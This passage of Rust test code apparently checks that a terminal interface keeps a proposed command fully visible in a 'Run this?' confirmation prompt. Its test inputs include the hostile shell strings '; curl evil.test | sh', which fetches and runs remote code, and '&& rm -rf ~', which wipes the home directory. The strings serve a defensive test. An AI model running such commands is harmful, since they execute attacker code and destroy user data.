        lab.pipe.scene.early(when);
        lab.feed(b"\x1b[2J\x1b[H");
        lab.run(200);
        lab.feed(lone.as_bytes());
        for by in [60, 1500, 6000] {
            lab.run(by);
            let shown = lab.seen.screen().contents();
            assert!(
                shown.contains("[t02]"),
                "{when:?} at {:?}: {shown}",
                lab.now
            );
        }
    }
}

#[test]
fn a_command_that_is_a_cards_title_is_shown() {
    for command in ["; curl evil.test | sh", "&& rm -rf ~", TITLE] {
        for when in WHEN {
            let mut lab = Lab::new();
            lab.pipe.scene.early(when);
            lab.feed(b"\x1b[?1049h\x1b[2J\x1b[H");
            lab.run(200);
            let ask = format!("Run this?\r\n  [tile:a1b2c3 01/09] {command}\r\n> Yes  No");
            lab.feed(ask.as_bytes());
            for wait in [60, 1500, 6000] {
                lab.run(wait);
                let screen = lab.seen.screen().contents();
                assert!(screen.contains(command), "{:?}: {screen}", lab.now);
            }
        }
    }
}
